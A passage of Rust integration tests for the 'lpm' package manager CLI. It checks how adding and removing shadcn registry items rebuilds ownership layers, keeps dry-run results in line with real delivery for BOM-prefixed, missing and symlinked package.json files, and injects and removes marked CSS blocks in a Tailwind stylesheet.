                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(10)
        );
        remove_all_top_down(&p);
        assert_eq!(p.read_file(mp), "// A\n");
    }

    // 9: Mixed Create + cycle overwrites re-derive cleanly into an unbroken chain ending at 1.
    {
        let p = setup();
        p.write_file(mp, "// 1\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg-2": make_ow_mode(&p, "pkg-2", "// 2\n", "// 0\n", None, 0o644),
                    "pkg-3": make_cr("// 0\n", Some(2)),
                    "pkg-0": make_ow_mode(&p, "pkg-0", "// 0\n", "// 2\n", None, 0o644),
                    "@t/pkg-1": make_shadcn(make_ow_mode(&p, "@t/pkg-1", "// 2\n", "// 1\n", None, 0o644), "pkg-1"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/pkg-1"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(5)
        );
    }

    // 10: UTF-8 BOM-prefixed package.json fails dry-run dependency reconciliation just like real delivery.
    {
        let p = setup();
        std::fs::write(
            p.path().join("package.json"),
            b"\xEF\xBB\xBF{\"name\":\"app\",\"version\":\"1.0.0\",\"dependencies\":{}}",
        )
        .unwrap();
        let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
            .args([
                "add",
                "@t/with-dep",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "BOM-prefixed package.json must fail dry-run dependency preview just like real delivery"
        );
    }
}

#[tokio::test]
async fn backfill_preserves_create_before_non_default_mode_overwrite_and_multi_recreate_gaps() {
    let mp = "src/components/ui/shared.tsx";
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n"}]
        })))
        .mount(&shadcn_server)
        .await;

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| -> String {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": sha(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({"version": "1.0.0", "files": {mp: f}})
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bp = backup_rel(pkg, mp);
            p.write_file(&bp, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": sha(inst),
                "action": "overwrite",
                "originalDigest": sha(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({"version": "1.0.0", "files": {mp: f}})
        };
    let make_shadcn = |mut rec: serde_json::Value, name: &str| {
        rec.as_object_mut().unwrap().remove("version");
        rec["source"] = json!({
            "kind": "shadcn",
            "url": format!("{}/r/{name}.json", shadcn_server.uri()),
            "itemDigest": sha(name),
            "itemName": name,
        });
        rec
    };
    let remove_all_top_down = |p: &TempProject| {
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut ordered: Vec<(u64, String)> = st["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        ordered.sort_by_key(|a| (std::cmp::Reverse(a.0), a.1.clone()));
        for (_, pkg) in ordered {
            lpm(p).args(["remove", &pkg]).assert().success();
        }
    };

    // 1: `Create(A)` followed by non-default-mode `Overwrite(A->B, 0600)` keeps
    // `Create(A)` at Layer 1 so full removal deletes the file with zero orphans.
    for pinned_create in [None, Some(1)] {
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "base": make_cr("// A\n", pinned_create),
                    "over": make_ow_mode(&p, "over", "// A\n", "// B\n", None, 0o600),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["base"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["over"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
        assert!(!p.path().join("lpm-sources.json").exists());
    }

    // 2: Three distinct delete-and-recreate `Create(A)` records fill all three
    // gaps cleanly and full removal deletes the file.
    {
        let p = setup();
        p.write_file(mp, "// D\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "c1": make_cr("// A\n", None),
                    "c2": make_cr("// A\n", None),
                    "c3": make_cr("// A\n", None),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "p4": make_ow_mode(&p, "p4", "// A\n", "// C\n", Some(4), 0o644),
                    "p6": make_ow_mode(&p, "p6", "// A\n", "// D\n", Some(6), 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let mut create_layers = [
            st["packages"]["c1"]["files"][mp]["layer"].as_u64().unwrap(),
            st["packages"]["c2"]["files"][mp]["layer"].as_u64().unwrap(),
            st["packages"]["c3"]["files"][mp]["layer"].as_u64().unwrap(),
        ];
        create_layers.sort_unstable();
        assert_eq!(create_layers, [1, 3, 5]);
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p4"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["p6"]["files"][mp]["layer"].as_u64(), Some(6));
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
        assert!(!p.path().join("lpm-sources.json").exists());
    }

    // 3: Clean native Create(A) + 0600/0755 self-loop + cycle reconstructs
    // the zero-broken-link chain nat@1, loop-a@2, p2@3, p3@4 and removes cleanly.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "loop-a": make_ow_mode(&p, "loop-a", "// A\n", "// A\n", None, 0o600),
                    "p2": make_ow_mode(&p, "p2", "// A\n", "// B\n", Some(2), 0o644),
                    "p3": make_ow_mode(&p, "p3", "// B\n", "// A\n", Some(3), 0o644),
                    "nat": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["nat"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st["packages"]["loop-a"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(st["packages"]["p2"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(4));
        remove_all_top_down(&p);
        assert!(!p.path().join(mp).exists());
        assert!(!p.path().join("lpm-sources.json").exists());
    }

    // 4: 0600 self-same overwrite co-owns shadcn Create(A) at L1, and 0600
    // dead-branch protection keeps 0600 at L1 on all-unlayered histories.
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// A\n", "// A\n", Some(1), 0o600),
                    "@t/co": make_shadcn(make_cr("// A\n", None), "co"),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(
            st["packages"]["@t/co"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );

        let p2 = setup();
        p2.write_file(mp, "// A\n");
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "loop-600": make_ow_mode(&p2, "loop-600", "// X\n", "// X\n", None, 0o600),
                    "pkg-1": make_ow_mode(&p2, "pkg-1", "// X\n", "// A\n", None, 0o644),
                    "pkg-2": make_ow_mode(&p2, "pkg-2", "// A\n", "// B\n", None, 0o644),
                    "@t/co-1": make_shadcn(make_cr("// A\n", None), "co-1"),
                }
            }))
            .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st2["packages"]["loop-600"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st2["packages"]["pkg-1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st2["packages"]["pkg-2"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st2["packages"]["@t/co-1"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );
    }
}

#[tokio::test]
async fn dry_run_matches_real_delivery_for_bom_missing_and_symlink_package_json() {
    let lpm_mock = crate::support::mock_registry::MockRegistry::start().await;
    let clsx_tarball = crate::support::mock_registry::make_tarball("clsx", "2.0.0");
    lpm_mock.with_package("clsx", "2.0.0", &clsx_tarball).await;

    let shadcn_server = MockServer::start().await;
    for (route, body) in [
        (
            "/r/nodeps.json",
            json!({
                "name": "nodeps",
                "type": "registry:ui",
                "files": [{"path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n"}]
            }),
        ),
        (
            "/r/withdep.json",
            json!({
                "name": "withdep",
                "type": "registry:ui",
                "dependencies": ["clsx@^2.0.0"],
                "files": [{"path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n"}]
            }),
        ),
        (
            "/r/withbare.json",
            json!({
                "name": "withbare",
                "type": "registry:ui",
                "dependencies": ["clsx"],
                "files": [{"path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n"}]
            }),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(body))
            .mount(&shadcn_server)
            .await;
    }

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let seed_stale_state = |p: &TempProject, key: &str, name: &str| {
        p.write_file("src/components/ui/other.tsx", "// OTHER\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    key: {
                        "source": {
                            "kind": "shadcn",
                            "url": format!("{}/r/{name}.json", shadcn_server.uri()),
                            "itemDigest": "sha256:old",
                            "itemName": name,
                        },
                        "files": {
                            "src/components/ui/other.tsx": {
                                "source": "other.tsx",
                                "digest": sha("// OTHER\n"),
                                "action": "create",
                                "layer": 1
                            }
                        },
                        "dependencies": {
                            "clsx": {
                                "section": "dependencies",
                                "spec": "^1.0.0",
                                "inserted": true
                            }
                        }
                    }
                }
            }))
            .unwrap(),
        );
    };

    // 1: BOM package.json + stale dep drop + empty new deps -> both succeed.
    let p_bom = setup();
    std::fs::write(
        p_bom.path().join("package.json"),
        b"\xEF\xBB\xBF{\"name\":\"app\",\"version\":\"1.0.0\",\"dependencies\":{\"clsx\":\"^1.0.0\"}}",
    )
    .unwrap();
    seed_stale_state(&p_bom, "@t/nodeps", "nodeps");
    let dry_out = crate::support::lpm_with_registry(&p_bom, &lpm_mock.url())
        .args([
            "add",
            "@t/nodeps",
            "--dry-run",
            "--json",
            "--yes",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry_out.status.success(), "BOM stale-drop dry-run failed");
    let dry_json: serde_json::Value = serde_json::from_slice(&dry_out.stdout).unwrap();
    assert_eq!(
        dry_json["dependencies_removed"][0]["name"].as_str(),
        Some("clsx")
    );
    let real_out = crate::support::lpm_with_registry(&p_bom, &lpm_mock.url())
        .args(["add", "@t/nodeps", "--json", "--yes", "--no-skills"])
        .output()
        .unwrap();
    assert!(real_out.status.success(), "BOM stale-drop real failed");
    let real_json: serde_json::Value = serde_json::from_slice(&real_out.stdout).unwrap();
    assert_eq!(
        real_json["dependencies_removed"][0]["name"].as_str(),
        Some("clsx")
    );

    // 2: Missing package.json + stale dep drop + empty new deps -> both fail.
    let p_missing = setup();
    std::fs::remove_file(p_missing.path().join("package.json")).unwrap();
    seed_stale_state(&p_missing, "@t/nodeps", "nodeps");
    let dry_miss = crate::support::lpm_with_registry(&p_missing, &lpm_mock.url())
        .args([
            "add",
            "@t/nodeps",
            "--dry-run",
            "--json",
            "--yes",
            "--no-skills",
        ])
        .output()
        .unwrap();
    let real_miss = crate::support::lpm_with_registry(&p_missing, &lpm_mock.url())
        .args(["add", "@t/nodeps", "--json", "--yes", "--no-skills"])
        .output()
        .unwrap();
    assert!(!dry_miss.status.success());
    assert!(!real_miss.status.success());

    // 3: BOM package.json + stale dep drop + new dep -> stale removal strips BOM, both succeed.
    let p_bom_new = setup();
    std::fs::write(
        p_bom_new.path().join("package.json"),
        b"\xEF\xBB\xBF{\"name\":\"app\",\"version\":\"1.0.0\",\"dependencies\":{\"old-dep\":\"^1.0.0\"}}",
    )
    .unwrap();
    p_bom_new.write_file("src/components/ui/other.tsx", "// OTHER\n");
    p_bom_new.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 4,
            "packages": {
                "@t/withdep": {
                    "source": {
                        "kind": "shadcn",
                        "url": format!("{}/r/withdep.json", shadcn_server.uri()),
                        "itemDigest": "sha256:old",
                        "itemName": "withdep",
                    },
                    "files": {
                        "src/components/ui/other.tsx": {
                            "source": "other.tsx",
                            "digest": sha("// OTHER\n"),
                            "action": "create",
                            "layer": 1
                        }
                    },
                    "dependencies": {
                        "old-dep": {
                            "section": "dependencies",
                            "spec": "^1.0.0",
                            "inserted": true
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );
    let dry_bom_new = crate::support::lpm_with_registry(&p_bom_new, &lpm_mock.url())
        .args([
            "add",
            "@t/withdep",
            "--dry-run",
            "--json",
            "--yes",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(
        dry_bom_new.status.success(),
        "BOM stale-drop + new dep dry-run must match real delivery: {}",
        String::from_utf8_lossy(&dry_bom_new.stderr)
    );
    let real_bom_new = crate::support::lpm_with_registry(&p_bom_new, &lpm_mock.url())
        .args(["add", "@t/withdep", "--json", "--yes", "--no-skills"])
        .output()
        .unwrap();
    assert!(
        real_bom_new.status.success(),
        "BOM stale-drop + new dep real failed: {}",
        String::from_utf8_lossy(&real_bom_new.stderr)
    );

    // 4: Symlinked package.json parity:
    // - write required (new dep or bare owned update) -> both fail with `package_json`
    // - no write required (stale dep absent, RetainExisting, or dangling symlink on dep-free add) -> both succeed
    // - orphan pruning -> retains transitive orphan owning a dep when package.json is a symlink (regular-file control prunes it)
    #[cfg(unix)]
    {
        // 4a: Symlink write required (new dep) -> both fail with matching `package_json` error_code.
        let p_sym = setup();
        std::fs::rename(
            p_sym.path().join("package.json"),
            p_sym.path().join("real-package.json"),
        )
        .unwrap();
        std::os::unix::fs::symlink(
            p_sym.path().join("real-package.json"),
            p_sym.path().join("package.json"),
        )
        .unwrap();
        let dry_sym = crate::support::lpm_with_registry(&p_sym, &lpm_mock.url())
            .args([
                "add",
                "@t/withdep",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real_sym = crate::support::lpm_with_registry(&p_sym, &lpm_mock.url())
            .args(["add", "@t/withdep", "--json", "--yes", "--no-skills"])
            .output()
            .unwrap();
        assert!(!dry_sym.status.success());
        assert!(!real_sym.status.success());
        let dry_sym_json: serde_json::Value = serde_json::from_slice(&dry_sym.stdout).unwrap();
        let real_sym_json: serde_json::Value = serde_json::from_slice(&real_sym.stdout).unwrap();
        assert_eq!(dry_sym_json["error_code"].as_str(), Some("package_json"));
        assert_eq!(real_sym_json["error_code"].as_str(), Some("package_json"));

        // 4b: Symlink read-only stale candidate already absent -> both succeed.
        let p_sym_noop = setup();
        std::fs::rename(
            p_sym_noop.path().join("package.json"),
            p_sym_noop.path().join("real-package.json"),
        )
        .unwrap();
        std::os::unix::fs::symlink(
            p_sym_noop.path().join("real-package.json"),
            p_sym_noop.path().join("package.json"),
        )
        .unwrap();
        seed_stale_state(&p_sym_noop, "@t/nodeps", "nodeps");
        let dry_noop = crate::support::lpm_with_registry(&p_sym_noop, &lpm_mock.url())
            .args([
                "add",
                "@t/nodeps",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real_noop = crate::support::lpm_with_registry(&p_sym_noop, &lpm_mock.url())
            .args(["add", "@t/nodeps", "--json", "--yes", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            dry_noop.status.success(),
            "read-only symlink stale check dry-run must succeed: {}",
            String::from_utf8_lossy(&dry_noop.stderr)
        );
        assert!(
            real_noop.status.success(),
            "read-only symlink stale check real must succeed: {}",
            String::from_utf8_lossy(&real_noop.stderr)
        );

        // 4c: Symlink read-only RetainExisting dep already present -> both succeed.
        let p_sym_retain = setup();
        p_sym_retain.write_file(
            "real-package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"}}"#,
        );
        std::fs::remove_file(p_sym_retain.path().join("package.json")).unwrap();
        std::os::unix::fs::symlink(
            p_sym_retain.path().join("real-package.json"),
            p_sym_retain.path().join("package.json"),
        )
        .unwrap();
        let dry_ret = crate::support::lpm_with_registry(&p_sym_retain, &lpm_mock.url())
            .args([
                "add",
                "@t/withdep",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real_ret = crate::support::lpm_with_registry(&p_sym_retain, &lpm_mock.url())
            .args(["add", "@t/withdep", "--json", "--yes", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            dry_ret.status.success(),
            "read-only symlink RetainExisting dry-run must succeed: {}",
            String::from_utf8_lossy(&dry_ret.stderr)
        );
        assert!(
            real_ret.status.success(),
            "read-only symlink RetainExisting real must succeed: {}",
            String::from_utf8_lossy(&real_ret.stderr)
        );

        // 4d: Dangling package.json symlink with dependency-free item -> both succeed.
        let p_dang = setup();
        std::fs::remove_file(p_dang.path().join("package.json")).unwrap();
        std::os::unix::fs::symlink(
            p_dang.path().join("nonexistent-package.json"),
            p_dang.path().join("package.json"),
        )
        .unwrap();
        let dry_dang = crate::support::lpm_with_registry(&p_dang, &lpm_mock.url())
            .args([
                "add",
                "@t/nodeps",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real_dang = crate::support::lpm_with_registry(&p_dang, &lpm_mock.url())
            .args(["add", "@t/nodeps", "--json", "--yes", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            dry_dang.status.success(),
            "dangling package.json symlink dry-run must succeed: {}",
            String::from_utf8_lossy(&dry_dang.stderr)
        );
        assert!(
            real_dang.status.success(),
            "dangling package.json symlink real must succeed: {}",
            String::from_utf8_lossy(&real_dang.stderr)
        );

        // 4e: Bare owned dependency update on symlinked package.json -> both dry-run and real
        // delivery fail closed with `package_json` even when resolved latest matches existing spec.
        let p_bare = setup();
        p_bare.write_file(
            "real-package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"}}"#,
        );
        std::fs::remove_file(p_bare.path().join("package.json")).unwrap();
        std::os::unix::fs::symlink(
            p_bare.path().join("real-package.json"),
            p_bare.path().join("package.json"),
        )
        .unwrap();
        p_bare.write_file("src/components/ui/other.tsx", "// OTHER\n");
        p_bare.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/withbare": {
                        "source": {
                            "kind": "shadcn",
                            "url": format!("{}/r/withbare.json", shadcn_server.uri()),
                            "itemDigest": "sha256:old",
                            "itemName": "withbare",
                        },
                        "files": {
                            "src/components/ui/other.tsx": {
                                "source": "other.tsx",
                                "digest": sha("// OTHER\n"),
                                "action": "create",
                                "layer": 1
                            }
                        },
                        "dependencies": {
                            "clsx": {
                                "section": "dependencies",
                                "spec": "^2.0.0",
                                "inserted": true
                            }
                        }
                    }
                }
            }))
            .unwrap(),
        );
        let dry_bare = crate::support::lpm_with_registry(&p_bare, &lpm_mock.url())
            .args([
                "add",
                "@t/withbare",
                "--dry-run",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real_bare = crate::support::lpm_with_registry(&p_bare, &lpm_mock.url())
            .args(["add", "@t/withbare", "--json", "--yes", "--no-skills"])
            .output()
            .unwrap();
        assert!(
            !dry_bare.status.success(),
            "bare owned update over symlinked package.json dry-run must fail"
        );
        assert!(
            !real_bare.status.success(),
            "bare owned update over symlinked package.json real must fail"
        );
        let dry_bare_json: serde_json::Value = serde_json::from_slice(&dry_bare.stdout).unwrap();
        let real_bare_json: serde_json::Value = serde_json::from_slice(&real_bare.stdout).unwrap();
        assert_eq!(dry_bare_json["error_code"].as_str(), Some("package_json"));
        assert_eq!(real_bare_json["error_code"].as_str(), Some("package_json"));

        // 4f: Orphan pruning retains a transitive orphan owning a dependency when
        // package.json is a symlink (even when real-package.json no longer lists the dep),
        // while a regular package.json control prunes the same orphan.
        let seed_orphan_state = |p: &TempProject| {
            p.write_file("src/components/ui/other.tsx", "// OLD\n");
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/orphan": {
                            "source": {
                                "kind": "shadcn",
                                "url": format!("{}/r/orphan.json", shadcn_server.uri()),
                                "itemDigest": "sha256:old",
                                "itemName": "orphan",
                            },
                            "transitive": true,
                            "requiredBy": ["@t/nodeps"],
                            "files": {
                                "src/components/ui/other.tsx": {
                                    "source": "other.tsx",
                                    "digest": sha("// OLD\n"),
                                    "action": "create",
                                    "layer": 1
                                }
                            },
                            "dependencies": {
                                "clsx": {
                                    "section": "dependencies",
                                    "spec": "^1.0.0",
                                    "inserted": true
                                }
                            }
                        }
                    }
                }))
                .unwrap(),
            );
        };
        let p_orph_ctrl = setup();
        seed_orphan_state(&p_orph_ctrl);
        let real_orph_ctrl = crate::support::lpm_with_registry(&p_orph_ctrl, &lpm_mock.url())
            .args([
                "add",
                "@t/nodeps",
                "--force",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            real_orph_ctrl.status.success(),
            "orphan regular package.json control failed: {}",
            String::from_utf8_lossy(&real_orph_ctrl.stderr)
        );
        let st_orph_ctrl: serde_json::Value =
            serde_json::from_str(&p_orph_ctrl.read_file("lpm-sources.json")).unwrap();
        assert!(
            st_orph_ctrl["packages"].get("@t/orphan").is_none(),
            "control: regular package.json without clsx must prune @t/orphan"
        );

        let p_orph = setup();
        std::fs::rename(
            p_orph.path().join("package.json"),
            p_orph.path().join("real-package.json"),
        )
        .unwrap();
        std::os::unix::fs::symlink(
            p_orph.path().join("real-package.json"),
            p_orph.path().join("package.json"),
        )
        .unwrap();
        seed_orphan_state(&p_orph);
        let dry_orph = crate::support::lpm_with_registry(&p_orph, &lpm_mock.url())
            .args([
                "add",
                "@t/nodeps",
                "--dry-run",
                "--force",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            dry_orph.status.success(),
            "orphan symlink dry-run failed: {}",
            String::from_utf8_lossy(&dry_orph.stderr)
        );
        let real_orph = crate::support::lpm_with_registry(&p_orph, &lpm_mock.url())
            .args([
                "add",
                "@t/nodeps",
                "--force",
                "--json",
                "--yes",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            real_orph.status.success(),
            "orphan symlink real failed: {}",
            String::from_utf8_lossy(&real_orph.stderr)
        );
        let st_orph: serde_json::Value =
            serde_json::from_str(&p_orph.read_file("lpm-sources.json")).unwrap();
        assert!(
            st_orph["packages"].get("@t/orphan").is_some(),
            "orphan owning a dependency must be retained when package.json is a symlink"
        );
    }
}

#[tokio::test]
async fn shadcn_tailwind_css_injection_updates_undoes_on_remove_and_preserves_user_edits() {
    let shadcn_server = MockServer::start().await;
    let css_v1 = json!({
        "$schema": "https://ui.shadcn.com/schema/registry-item.json",
        "name": "accordion",
        "type": "registry:ui",
        "files": [{
            "path": "registry/new-york-v4/ui/accordion.tsx",
            "type": "registry:ui",
            "content": "export const Accordion = () => 'v1';\n"
        }],
        "cssVars": {
            "theme": {
                "animate-accordion-down": "accordion-down 0.2s ease-out"
            },
            "light": {
                "surface": "oklch(1 0 0)"
            },
            "dark": {
                "surface": "oklch(0.145 0 0)"
            }
        },
        "css": {
            "@keyframes accordion-down": {
                "from": { "height": "0" },
                "to": { "height": "var(--radix-accordion-content-height)" }
            }
        }
    });
    Mock::given(method("GET"))
        .and(path("/r/accordion.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(css_v1))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"css-inject-app","version":"1.0.0"}"#);
    project.write_file(
        "tsconfig.json",
        r#"{"compilerOptions":{"paths":{"~/*":["./src/*"]}}}"#,
    );
    let components = json!({
        "$schema": "https://ui.shadcn.com/schema.json",
        "style": "new-york",
        "tsx": true,
        "tailwind": {
            "css": "src/app/globals.css"
        },
        "aliases": {
            "components": "~/components",
            "utils": "~/lib/utils",
            "ui": "~/components/ui",
            "lib": "~/lib",
            "hooks": "~/hooks"
        },
        "registries": {
            "@kit": format!("{}/r/{{name}}.json", shadcn_server.uri())
        }
    });
    project.write_file(
        "components.json",
        &serde_json::to_string_pretty(&components).unwrap(),
    );
    let original_css = "@import \"tailwindcss\";\n\n:root {\n  --brand: #111;\n}\n";
    project.write_file("src/app/globals.css", original_css);

    // 1. First install injects the marked CSS block and records schemaVersion 5.
    lpm(&project)
        .args([
            "add",
            "@kit/accordion",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    let after_install = project.read_file("src/app/globals.css");
    assert!(
        after_install.starts_with(original_css),
        "original CSS must remain intact:\n{after_install}"
    );
    assert!(
        after_install.contains("/* lpm:start @kit/accordion */"),
        "expected lpm start marker:\n{after_install}"
    );
    assert!(
        after_install.contains("--animate-accordion-down: accordion-down 0.2s ease-out;"),
        "expected @theme token:\n{after_install}"
    );
    assert!(
        after_install.contains("@keyframes accordion-down"),
        "expected keyframes rule:\n{after_install}"
    );
    let sources: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert_eq!(sources["schemaVersion"], 5);
    assert_eq!(
        sources["packages"]["@kit/accordion"]["cssInjection"]["file"],
        "src/app/globals.css"
    );

    // 2. Idempotent re-add produces identical CSS without duplicating markers.
    lpm(&project)
        .args([
            "add",
            "@kit/accordion",
            "--yes",
            "--force",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let after_readd = project.read_file("src/app/globals.css");
    assert_eq!(after_readd, after_install);
    assert_eq!(
        after_readd
            .matches("/* lpm:start @kit/accordion */")
            .count(),
        1
    );

    // 3. Clean `lpm remove` strips the untouched block and restores the exact original bytes.
    lpm(&project)
        .args(["remove", "@kit/accordion"])
        .assert()
        .success();
    assert_eq!(project.read_file("src/app/globals.css"), original_css);

    // 4. Re-install, customize the injected block, and verify `lpm remove` preserves the user edit.
    lpm(&project)
        .args([
            "add",
            "@kit/accordion",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let customized_css = project
